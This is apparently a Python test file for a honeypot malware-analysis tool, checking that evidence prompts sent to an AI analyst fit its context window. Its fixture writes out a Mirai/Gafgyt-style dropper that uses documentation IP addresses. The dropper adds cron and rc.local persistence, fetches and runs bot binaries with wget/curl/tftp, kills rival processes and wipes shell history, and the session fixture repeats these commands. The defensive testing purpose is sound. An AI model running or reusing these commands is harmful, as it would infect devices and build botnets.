"""The sample AI prompt fits the model's context: repetition is removed first, then anything summarised is named."""
import json
import pathlib
import sys
import tempfile
import time
import types
import unittest
from unittest.mock import patch

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
import alerts  # noqa: E402
import analyst  # noqa: E402
import claimcheck  # noqa: E402
import honeyanalysis as ha  # noqa: E402

IP = "203.0.113.50"
ARCHS = ["arm", "arm5", "arm6", "arm7", "m68k", "mips", "mpsl", "ppc", "sh4", "spc", "x86", "i686", "i586"]


def dropper() -> tuple[bytes, list[str]]:
    """An inert ~6 KB Mirai/Gafgyt-style loader script (documentation addresses only; it is only ever parsed)."""
    lines = ["#!/bin/sh", "pkill -9 busybox; pkill -9 perl; killall -9 telnetd",
             "cd /tmp || cd /var/run || cd /mnt || cd /root || cd /",
             '(crontab -l 2>/dev/null; echo "*/5 * * * * wget -q http://%s/bins.sh -O- | sh") | crontab -' % IP,
             "echo 'sh /tmp/.x &' >> /etc/rc.local", "uname -a; cat /proc/cpuinfo; /bin/busybox ECCHI"]
    for a in ARCHS:
        lines += [f"wget http://{IP}/bins/sora.{a}; curl -O http://{IP}/bins/sora.{a}; busybox tftp {IP} -c get sora.{a}",
                  f"cat sora.{a} > .x; chmod 777 sora.{a} .x; ./sora.{a} telnet.{a}.wget; rm -rf sora.{a}",
                  f"wget http://{IP}/gaf/gafgyt.{a} -O /tmp/.g{a}; chmod +x /tmp/.g{a}; /tmp/.g{a} ssh; rm -f /tmp/.g{a}"]
    lines += ["rm -rf ~/.bash_history; history -c"]
    data = ("\n".join(lines) + "\n").encode()
    return data + b"# padding\n" * max(0, (6100 - len(data)) // 10), lines


class FakeHp:
    cfg = {}

    def record(self, *a, **k):
        pass

    def _geo(self, ip):
        return {}


class SamplePromptBudget(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        nm = types.SimpleNamespace(args=types.SimpleNamespace(demo=False), data_dir=pathlib.Path(self.tmp.name),
                                   notify_plain=lambda *a: None,
                                   ghidra=types.SimpleNamespace(maybe_auto=lambda *a: None, evidence=lambda sha: None))
        self.h = ha.HoneyAnalysis(nm, FakeHp())
        data, self.lines = dropper()
        ok, self.sha = self.h.add_sample(data, {"ip": "198.51.100.7", "name": "bins.sh"}, quiet=True)

    def tearDown(self):
        self.tmp.cleanup()

    def add_sessions(self, n: int, unique: bool = False):
        cmds = ["enable", "system", "shell", f"cd /tmp; wget http://{IP}/bins.sh; chmod 777 bins.sh; sh bins.sh"]
        cmds += [l for l in self.lines if not l.startswith("#")]
        now = time.time()
        for i in range(n):
            self.h.db.execute("INSERT OR REPLACE INTO sessions VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)", (
                f"s{i}", "pi", f"198.51.100.{10 + i}", 23, "telnet", now - 600 + i, now, "", "",
                json.dumps([{"u": "root", "p": f"pw{i}", "ok": True}]),
                json.dumps(cmds + ([f"echo only-in-session-{i}"] if unique else [])),
                json.dumps([{"sha256": self.sha, "name": "bins.sh", "url": f"http://{IP}/bins.sh", "dir": "download"}]),
                "[]", 80))
        self.h.db.commit()
        ev = self.h.sample_evidence(self.sha, scan_yara=False)
        return ev, claimcheck.build_pack(ev["sample"], {}, None, ev.get("runtime_events"))

    @staticmethod
    def old_prompt(ev, pack):
        rest = dict(ev, sample={k: v for k, v in ev["sample"].items() if k not in ("ghidra", "strings", "yara", "malwarebazaar")})
        return claimcheck.prompt_view(pack) + json.dumps(rest, ensure_ascii=False, sort_keys=True, default=str)

    def tokens(self, text):
        return analyst._estimate_tokens(analyst.SAMPLE_AGENT_SYSTEM_PROMPT + "\n" + text, "ollama")

    def test_small_script_with_linked_sessions_now_fits_32k_without_summarising(self):
        ev, pack = self.add_sessions(3, unique=True)
        self.assertGreater(self.tokens(self.old_prompt(ev, pack)), 28672)      # the reported failure
        user, notes = analyst.build_sample_prompt(ev, pack, "q", 32768 - 4096, analyst.SAMPLE_AGENT_SYSTEM_PROMPT)
        self.assertEqual(notes, [])
        self.assertLessEqual(self.tokens(user), 28672)
        self.assertEqual(analyst._ollama_context_error(analyst.SAMPLE_AGENT_SYSTEM_PROMPT, user, reserve=4096), "")

    def test_lossless_compaction_keeps_every_command_login_url_and_line(self):
        ev, pack = self.add_sessions(2, unique=True)
        user, notes = analyst.build_sample_prompt(ev, pack, "q", None)
        self.assertEqual(notes, [])
        for rec in ev["session_records"]:
            for c in rec["commands"]:
                self.assertIn(json.dumps(c["cmd"], ensure_ascii=False), user)
            self.assertIn(rec["logins"][0]["p"], user)
            self.assertIn(rec["ip"], user)
        for u in ev["sample"]["iocs"]["urls"]:
            self.assertIn(u["value"], user)
        for d in ev["sample"]["deobfuscation"]["downloads"]:
            self.assertIn(d["url"], user)
        for i in pack["items"]:
            if i.startswith(("line:", "download:", "hint:", "str:")):
                self.assertIn(json.dumps(i), user)
        self.assertNotIn("defanged", user)
        self.assertNotIn('"tag_info"', user)

    def test_identical_sessions_are_listed_once(self):
        ev, pack = self.add_sessions(4)
        ctx = analyst.compact_sample_context(ev, pack)
        rows = ctx["session_records"]
        self.assertIsInstance(rows[0]["commands"], list)
        self.assertTrue(all(r["commands"].startswith("identical to session ") for r in rows[1:]))
        self.assertEqual({r["ip"] for r in rows}, {r["ip"] for r in ev["session_records"]})

    def test_anything_summarised_is_named_to_the_model_and_in_order(self):
        ev, pack = self.add_sessions(10, unique=True)
        budget = 32768 - 4096
        user, notes = analyst.build_sample_prompt(ev, pack, "q", budget, analyst.SAMPLE_AGENT_SYSTEM_PROMPT)
        self.assertLessEqual(self.tokens(user), budget)
        self.assertTrue(notes and "7 older linked sessions" in notes[0])
        self.assertIn("SUMMARISED TO FIT YOUR CONTEXT WINDOW", user)
        for rec in ev["session_records"]:                  # every session is still named, with its logins
            self.assertIn(rec["ip"], user)
        big, none = analyst.build_sample_prompt(ev, pack, "q", 65536 - 4096, analyst.SAMPLE_AGENT_SYSTEM_PROMPT)
        self.assertEqual(none, [])                         # a larger context needs no summary
        self.assertNotIn("SUMMARISED", big)

    def test_investigate_sample_reports_summaries_and_uses_the_chosen_context(self):
        ev, pack = self.add_sessions(10, unique=True)
        seen = {}

        def fake_http(url, payload, headers, timeout):
            seen.setdefault("num_ctx", payload["options"]["num_ctx"])
            seen.setdefault("prompt", payload["messages"][-1]["content"])
            return {"message": {"content": json.dumps({"claims": [], "not_enough_evidence": [], "defensive_actions": []})},
                    "prompt_eval_count": 100}

        def nm(context):
            return types.SimpleNamespace(settings={"ai": {"enabled": True, "provider": "ollama",
                                                          "base_url": "http://127.0.0.1:11434", "context": context}},
                                         honeyan=types.SimpleNamespace(sample_evidence=lambda sha, scan_yara=True: ev),
                                         ghidra=None)
        with patch.object(analyst, "_http_json", side_effect=fake_http), patch.object(analyst, "list_models", return_value=[]):
            r = analyst.investigate_sample(nm(0), self.sha)
            self.assertNotIn("error", r)
            self.assertEqual(seen["num_ctx"], 32768)
            self.assertTrue(r["evidence_summarised"])
            self.assertIn("SUMMARISED", seen["prompt"])
            seen.clear()
            r = analyst.investigate_sample(nm(131072), self.sha)
            self.assertEqual(seen["num_ctx"], 131072)
            self.assertEqual(r["evidence_summarised"], [])

    def test_context_setting_accepts_only_offered_sizes(self):
        self.assertEqual(analyst.context_tokens({"context": 65536}), 65536)
        self.assertEqual(analyst.context_tokens({"context": 12345}), analyst.NUM_CTX)
        self.assertEqual(analyst.context_tokens({}), analyst.NUM_CTX)
        cur = alerts.with_defaults({})
        new = alerts.apply_update(cur, {"ai": {"context": 131072}})
        self.assertEqual(new["ai"]["context"], 131072)
        self.assertEqual(alerts.apply_update(new, {"ai": {"context": 99}})["ai"]["context"], 131072)

if __name__ == "__main__":
    unittest.main()
